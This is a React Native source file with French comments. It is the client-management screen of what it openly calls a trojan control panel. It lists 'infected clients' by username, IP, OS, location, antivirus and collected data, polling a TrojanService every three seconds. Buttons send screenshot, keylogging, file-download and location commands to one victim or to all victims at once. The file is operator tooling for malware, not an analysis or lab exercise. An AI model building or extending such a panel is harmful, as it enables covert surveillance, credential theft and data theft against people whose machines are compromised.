/**
 * ÉCRAN GESTION DES CLIENTS
 * =========================
 * Liste et contrôle des clients infectés
 */

import React, {useState, useEffect} from 'react';
import {
  View,
  StyleSheet,
  FlatList,
  RefreshControl,
  Alert,
  Modal,
} from 'react-native';
import {
  Card,
  Title,
  Paragraph,
  Button,
  Chip,
  Avatar,
  List,
  FAB,
  Portal,
  Dialog,
} from 'react-native-paper';
import Icon from 'react-native-vector-icons/MaterialCommunityIcons';

import TrojanService from '../services/TrojanService';

const ClientsScreen = ({route}) => {
  const [clients, setClients] = useState([]);
  const [refreshing, setRefreshing] = useState(false);
  const [selectedClient, setSelectedClient] = useState(null);
  const [showClientDialog, setShowClientDialog] = useState(false);

  useEffect(() => {
    loadClients();
    
    const interval = setInterval(loadClients, 3000);
    return () => clearInterval(interval);
  }, []);

  const loadClients = async () => {
    try {
      const clientsList = await TrojanService.getClients();
      setClients(clientsList);
    } catch (error) {
      console.error('Erreur chargement clients:', error);
    }
  };

  const onRefresh = async () => {
    setRefreshing(true);
    await loadClients();
    setRefreshing(false);
  };

  const getClientIcon = (os) => {
    if (os.toLowerCase().includes('windows')) return 'microsoft-windows';
    if (os.toLowerCase().includes('android')) return 'android';
    if (os.toLowerCase().includes('ios')) return 'apple-ios';
    if (os.toLowerCase().includes('linux')) return 'linux';
    if (os.toLowerCase().includes('mac')) return 'apple';
    return 'laptop';
  };

  const getStatusColor = (lastSeen) => {
    const now = new Date();
    const lastSeenDate = new Date(lastSeen);
    const diffMinutes = (now - lastSeenDate) / (1000 * 60);
    
    if (diffMinutes < 5) return '#27ae60'; // Vert - en ligne
    if (diffMinutes < 15) return '#f39c12'; // Orange - récent
    return '#e74c3c'; // Rouge - déconnecté
  };

  const getStatusText = (lastSeen) => {
    const now = new Date();
    const lastSeenDate = new Date(lastSeen);
    const diffMinutes = (now - lastSeenDate) / (1000 * 60);
    
    if (diffMinutes < 1) return 'En ligne';
    if (diffMinutes < 5) return `${Math.floor(diffMinutes)}m`;
    if (diffMinutes < 60) return `${Math.floor(diffMinutes)}m`;
    return `${Math.floor(diffMinutes / 60)}h`;
  };

  const showClientDetails = (client) => {
    setSelectedClient(client);
    setShowClientDialog(true);
  };

  const sendCommand = async (clientId, command) => {
    try {
      Alert.alert(
        'Confirmer l\'action',
        `Êtes-vous sûr de vouloir envoyer "${command}" au client ${clientId}?`,
        [
          {text: 'Annuler', style: 'cancel'},
          {
            text: 'Confirmer',
            onPress: async () => {
              const result = await TrojanService.sendCommand(clientId, command);
              Alert.alert(
                'Commande envoyée',
                result.success ? 'Commande exécutée avec succès' : 'Échec de la commande'
              );
            }
          }
        ]
      );
    } catch (error) {
      Alert.alert('Erreur', 'Impossible d\'envoyer la commande');
    }
  };

  const ClientCard = ({client}) => (
    <Card style={styles.clientCard} onPress={() => showClientDetails(client)}>
      <Card.Content>
        <View style={styles.clientHeader}>
          <Avatar.Icon
            size={48}
            icon={getClientIcon(client.os)}
            style={[styles.clientAvatar, {backgroundColor: getStatusColor(client.lastSeen)}]}
          />
          <View style={styles.clientInfo}>
            <Title style={styles.clientName}>{client.computerName}</Title>
            <Paragraph style={styles.clientDetails}>
              {client.username}@{client.ip}
            </Paragraph>
            <View style={styles.clientMeta}>
              <Chip
                mode="outlined"
                compact
                icon="monitor"
                style={styles.osChip}>
                {client.os}
              </Chip>
              <Chip
                mode="outlined"
                compact
                icon="clock"
                style={[styles.statusChip, {borderColor: getStatusColor(client.lastSeen)}]}>
                {getStatusText(client.lastSeen)}
              </Chip>
            </View>
          </View>
        </View>
        
        <View style={styles.clientStats}>
          <View style={styles.statItem}>
            <Icon name="file-download" size={16} color="#3498db" />
            <Paragraph style={styles.statText}>{client.dataCollected}</Paragraph>
          </View>
          <View style={styles.statItem}>
            <Icon name="map-marker" size={16} color="#e74c3c" />
            <Paragraph style={styles.statText}>{client.location || 'Inconnue'}</Paragraph>
          </View>
          <View style={styles.statItem}>
            <Icon name="shield" size={16} color="#f39c12" />
            <Paragraph style={styles.statText}>{client.antivirus || 'Aucun'}</Paragraph>
          </View>
        </View>

        <View style={styles.actionButtons}>
          <Button
            mode="outlined"
            compact
            icon="camera"
            onPress={() => sendCommand(client.id, 'screenshot')}
            style={styles.actionBtn}>
            Capture
          </Button>
          <Button
            mode="outlined"
            compact
            icon="keyboard"
            onPress={() => sendCommand(client.id, 'keylog')}
            style={styles.actionBtn}>
            Keylog
          </Button>
          <Button
            mode="outlined"
            compact
            icon="file-download"
            onPress={() => sendCommand(client.id, 'download')}
            style={styles.actionBtn}>
            Fichiers
          </Button>
        </View>
      </Card.Content>
    </Card>
  );

  return (
    <View style={styles.container}>
      <FlatList
        data={clients}
        keyExtractor={(item) => item.id}
        renderItem={({item}) => <ClientCard client={item} />}
        refreshControl={
          <RefreshControl refreshing={refreshing} onRefresh={onRefresh} />
        }
        ListEmptyComponent={() => (
          <View style={styles.emptyState}>
            <Icon name="laptop-off" size={64} color="#7f8c8d" />
            <Title style={styles.emptyTitle}>Aucun client connecté</Title>
            <Paragraph style={styles.emptyText}>
              Les clients infectés apparaîtront ici une fois connectés au serveur
            </Paragraph>
          </View>
        )}
      />

      {/* Dialog détails client */}
      <Portal>
        <Dialog
          visible={showClientDialog}
          onDismiss={() => setShowClientDialog(false)}>
          <Dialog.Title>Détails du Client</Dialog.Title>
          <Dialog.Content>
            {selectedClient && (
              <>
                <List.Item
                  title="Nom d'ordinateur"
                  description={selectedClient.computerName}
                  left={(props) => <Icon name="laptop" {...props} />}
                />
                <List.Item
                  title="Utilisateur"
                  description={selectedClient.username}
                  left={(props) => <Icon name="account" {...props} />}
                />
                <List.Item
                  title="Adresse IP"
                  description={selectedClient.ip}
                  left={(props) => <Icon name="ip-network" {...props} />}
                />
                <List.Item
                  title="Système d'exploitation"
                  description={selectedClient.os}
                  left={(props) => <Icon name="information" {...props} />}
                />
                <List.Item
                  title="Première connexion"
                  description={selectedClient.firstSeen}
                  left={(props) => <Icon name="clock-start" {...props} />}
                />
                <List.Item
                  title="Dernière activité"
                  description={selectedClient.lastSeen}
                  left={(props) => <Icon name="clock-end" {...props} />}
                />
              </>
            )}
          </Dialog.Content>
          <Dialog.Actions>
            <Button onPress={() => setShowClientDialog(false)}>Fermer</Button>
            <Button
              mode="contained"
              onPress={() => {
                setShowClientDialog(false);
                // Ouvrir écran de commandes pour ce client
              }}>
              Contrôler
            </Button>
          </Dialog.Actions>
        </Dialog>
      </Portal>

      {/* FAB pour actions globales */}
      <FAB
        style={styles.fab}
        icon="broadcast"
        label="Actions Globales"
        onPress={() => {
          Alert.alert(
            'Actions Globales',
            'Choisir une action à appliquer à tous les clients:',
            [
              {text: 'Annuler', style: 'cancel'},
              {text: 'Screenshot Global', onPress: () => sendCommand('all', 'screenshot')},
              {text: 'Keylog Global', onPress: () => sendCommand('all', 'keylog')},
              {text: 'Localisation', onPress: () => sendCommand('all', 'location')},
            ]
          );
        }}
      />
    </View>
  );
};

const styles = StyleSheet.create({
  container: {
    flex: 1,
    backgroundColor: '#2c3e50',
    padding: 16,
  },
  clientCard: {
    marginBottom: 12,
    backgroundColor: '#34495e',
  },
  clientHeader: {
    flexDirection: 'row',
    marginBottom: 12,
  },
  clientAvatar: {
    marginRight: 12,
  },
  clientInfo: {
    flex: 1,
  },
  clientName: {
    color: '#ecf0f1',
    fontSize: 16,
    marginBottom: 4,
  },
  clientDetails: {
    color: '#bdc3c7',
    fontSize: 12,
    marginBottom: 8,
  },
  clientMeta: {
    flexDirection: 'row',
  },
  osChip: {
    marginRight: 8,
    height: 24,
  },
  statusChip: {
    height: 24,
  },
  clientStats: {
    flexDirection: 'row',
    justifyContent: 'space-around',
    marginBottom: 12,
    paddingVertical: 8,
    borderTopWidth: 1,
    borderTopColor: '#3e5469',
  },
  statItem: {
    alignItems: 'center',
  },
  statText: {
    color: '#bdc3c7',
    fontSize: 10,
    marginTop: 2,
  },
  actionButtons: {
    flexDirection: 'row',
    justifyContent: 'space-around',
  },
  actionBtn: {
    flex: 1,
    marginHorizontal: 2,
  },
  emptyState: {
    flex: 1,
    justifyContent: 'center',
    alignItems: 'center',
    paddingVertical: 60,
  },
  emptyTitle: {
    color: '#7f8c8d',
    marginTop: 16,
  },
  emptyText: {
    color: '#7f8c8d',
    textAlign: 'center',
    marginTop: 8,
  },
  fab: {
    position: 'absolute',
    margin: 16,
    right: 0,
    bottom: 0,
    backgroundColor: '#e74c3c',
  },
});

export default ClientsScreen;